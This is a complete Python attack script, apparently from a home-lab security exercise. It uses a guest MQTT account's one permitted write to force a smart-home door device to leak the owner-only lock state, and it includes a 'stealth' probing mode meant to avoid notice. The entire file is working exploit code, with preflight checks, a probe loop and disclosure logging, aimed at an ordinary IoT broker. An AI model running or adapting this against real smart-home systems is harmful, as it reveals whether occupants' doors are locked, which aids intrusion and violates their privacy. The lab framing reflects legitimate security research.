#!/usr/bin/env python3
"""lock_state_oracle.py — LAB USE ONLY. attack2 (confidentiality), ACTIVE vector.

Same finding as passive_snoop.py (door/info payloads leak the owner-only lock
state), but on demand: instead of waiting for the household to act, the guest
uses the ONE write it is allowed — publish to smarthome/door/position — to force
the door device to emit a fresh door/info, then reads the leaked lock/state.

Why a position command forces a disclosure (firmware door.cpp, changeState()):
  - any OPEN/CLOSED command emits door/info — even a no-op returns
    {"event":"state_unchanged", ... "lock":"LOCKED" ...}.

Staying non-intrusive: opening a CLOSED or LOCKED door changes the physical door
and (OPEN while LOCKED) sets off the alarm. So this tool ECHOES the door's
*current* position (learned by listening first). Re-asserting the current
position yields state_unchanged — no physical change — while still forcing the
lock field to be disclosed.

SAFE guard (structural): the prober NEVER publishes "OPEN" unless the door is
already OPEN (in which case it is a no-op echo). The only alarm-tripping
transition is entering OPEN_LOCKED, i.e. opening a locked door; never sending a
CLOSED->OPEN command makes that unreachable from this tool. When the position is
still unknown it probes "CLOSED", which at worst closes an open door (never
opens one, so it cannot trip the alarm).

Modes (env ORACLE_MODE):
  stealth  (default) — probe only after SILENT_TIMEOUT of no traffic; stay quiet
                       while organic events flow. Minimal footprint / stealthier.
  steady             — probe every PROBE_INTERVAL regardless.
  oneshot            — force one disclosure, print the lock state, exit.
Each probe records probe->response latency as a door-device liveness signal.

Attacker model: authenticated guest, on-LAN, no TLS break, not admin — see
scripts/confidentiality/MODEL.md. Password: $MQTT_GUEST_PASSWORD or prompted; never stored.
"""

import getpass
import json
import os
import ssl
import sys
import threading
import time
from datetime import datetime

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP      = "192.168.0.16"
HOSTNAME       = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT           = 8883
USER           = "guest"
CA_FILE        = os.path.expanduser("~/mqtt-ca/ca.crt")

SUB_TOPIC        = "smarthome/door/info"       # read the disclosure here
PUB_TOPIC        = "smarthome/door/position"   # the one write guest is allowed
QOS              = 1
MODE             = os.environ.get("ORACLE_MODE", "stealth").lower()
PROBE_INTERVAL   = 5        # steady mode: seconds between forced disclosures
SILENT_TIMEOUT   = 10       # stealth mode: probe only after this much silence
RESPONSE_TIMEOUT = 5        # flag the door device as unresponsive after this
INITIAL_PROBE    = "CLOSED" # used ONLY if position is still unknown (closes an open
                            # door at worst; never opens one -> cannot trip the alarm)


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1: CONNACK + SUBACK, publish noted) ──
def preflight(password, sub_topic, pub_topic):
    state = {"conn": None, "sub": None}
    ev = {"conn": threading.Event(), "sub": threading.Event()}

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev["conn"].set()

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        state["sub"] = reason_codes[0]
        ev["sub"].set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not ev["conn"].wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        c.subscribe(sub_topic, qos=QOS)
        if not ev["sub"].wait(10):
            print(f"[preflight] no SUBACK for {sub_topic}", file=sys.stderr, flush=True)
            return False
        if state["sub"].is_failure:
            print(f"[preflight] NOT authorized to subscribe {sub_topic}: "
                  f"{state['sub']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] subscribe {sub_topic} authorized ({state['sub']}).",
              file=sys.stderr, flush=True)
        print(f"[preflight] NOTE (MQTT 3.1.1): cannot confirm publish "
              f"authorization to {pub_topic}; denied publishes are silently "
              f"dropped. Relies on dynsec granting guest publishClientSend there.",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── ORACLE ─────────────────────────────────────────────────────────────
obs = {"door": None, "lock": None, "got": threading.Event(),
       "last_rx": 0.0, "probe_sent": None}


def safe_probe_value():
    """Position to (re)assert. SAFE guard: only ever send OPEN if the door is
    ALREADY open (a no-op echo); otherwise CLOSED. This can never command a
    CLOSED->OPEN transition, so it can never trip the alarm."""
    return "OPEN" if obs["door"] == "OPEN" else "CLOSED"


def on_message(client, userdata, msg):
    now = time.monotonic()
    ts = datetime.now().strftime("%H:%M:%S")
    try:
        d = json.loads(msg.payload.decode("utf-8", "replace"))
    except Exception:
        return
    if not isinstance(d, dict):
        return
    door = str(d.get("door", "?"))
    lock = str(d.get("lock", "?"))
    state = str(d.get("state", "?"))
    event = str(d.get("event", "?"))
    if door not in ("?", "None"):
        obs["door"] = door
    if lock not in ("?", "None"):
        obs["lock"] = lock
    obs["last_rx"] = now
    lat = ""
    if obs["probe_sent"] is not None:
        lat = f"  (probe->disclosure {(now - obs['probe_sent']) * 1000:.0f} ms)"
        obs["probe_sent"] = None
    obs["got"].set()
    print(f"{ts}  disclosed: [LEAK] lock={lock:<9} door={door:<7} "
          f"state={state}  (event={event}){lat}", file=sys.stderr, flush=True)


def _send_probe(client):
    pos = safe_probe_value()
    obs["probe_sent"] = time.monotonic()
    client.publish(PUB_TOPIC, pos, qos=QOS)
    print(f"[oracle] probed {PUB_TOPIC} <- {pos!r} (forcing a fresh door/info)",
          file=sys.stderr, flush=True)


def prober(client, stop):
    # Learn the current position first so we only ever re-assert it (no change).
    if not obs["got"].wait(SILENT_TIMEOUT):
        print(f"[oracle] no organic event in {SILENT_TIMEOUT}s; sending one "
              f"INITIAL_PROBE={INITIAL_PROBE!r} to kick-start (never opens the "
              f"door, so it cannot trip the alarm).", file=sys.stderr, flush=True)
    while not stop.is_set():
        if MODE == "stealth":
            # Only probe when the channel has been silent: stay quiet while the
            # household (or anyone) is already generating door/info events.
            quiet = time.monotonic() - obs["last_rx"]
            if quiet < SILENT_TIMEOUT:
                stop.wait(min(1.0, SILENT_TIMEOUT - quiet))
                continue
        _send_probe(client)
        if not obs["got"].wait(RESPONSE_TIMEOUT) and obs["probe_sent"] is not None:
            print(f"[oracle] no disclosure within {RESPONSE_TIMEOUT}s — door "
                  f"device may be offline.", file=sys.stderr, flush=True)
            obs["probe_sent"] = None
        obs["got"].clear()
        stop.wait(PROBE_INTERVAL if MODE == "steady" else 1.0)


# ── MAIN ────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    password = get_password()

    if MODE not in ("stealth", "steady", "oneshot"):
        print(f"[ABORT] unknown ORACLE_MODE={MODE!r} "
              f"(use stealth | steady | oneshot).", file=sys.stderr, flush=True)
        sys.exit(2)

    print("=" * 56, file=sys.stderr, flush=True)
    print(" attack2/confidentiality — ACTIVE door-state oracle", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP} (as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Read   : {SUB_TOPIC}   Probe write: {PUB_TOPIC}", file=sys.stderr, flush=True)
    print(f" Mode   : {MODE}", file=sys.stderr, flush=True)
    print(" Goal   : force on-demand disclosure of the owner-only lock state", file=sys.stderr, flush=True)
    print("=" * 56, file=sys.stderr, flush=True)

    if not preflight(password, SUB_TOPIC, PUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials / ACLs.", file=sys.stderr, flush=True)
        sys.exit(1)

    c = make_client("", password)
    c.on_message = on_message
    c.connect(HOSTNAME, PORT, keepalive=60)
    c.subscribe(SUB_TOPIC, qos=QOS)
    c.loop_start()

    if MODE == "oneshot":
        # Learn position (briefly) so the echo is a true no-op, then force one
        # disclosure, print the lock state, and exit.
        obs["got"].wait(SILENT_TIMEOUT)
        obs["got"].clear()
        _send_probe(c)
        got = obs["got"].wait(RESPONSE_TIMEOUT)
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass
        if got:
            print(f"[result] lock = {obs['lock']}, door = {obs['door']}.",
                  file=sys.stderr, flush=True)
            sys.exit(0)
        print("[result] no disclosure — door device may be offline.",
              file=sys.stderr, flush=True)
        sys.exit(1)

    stop = threading.Event()
    t = threading.Thread(target=prober, args=(c, stop), daemon=True)
    t.start()
    print("[active] oracle running. Ctrl+C to stop.", file=sys.stderr, flush=True)
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"\n[!] Stopping. last disclosed lock = {obs['lock']}, "
              f"door = {obs['door']}.", file=sys.stderr, flush=True)
        stop.set()
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass
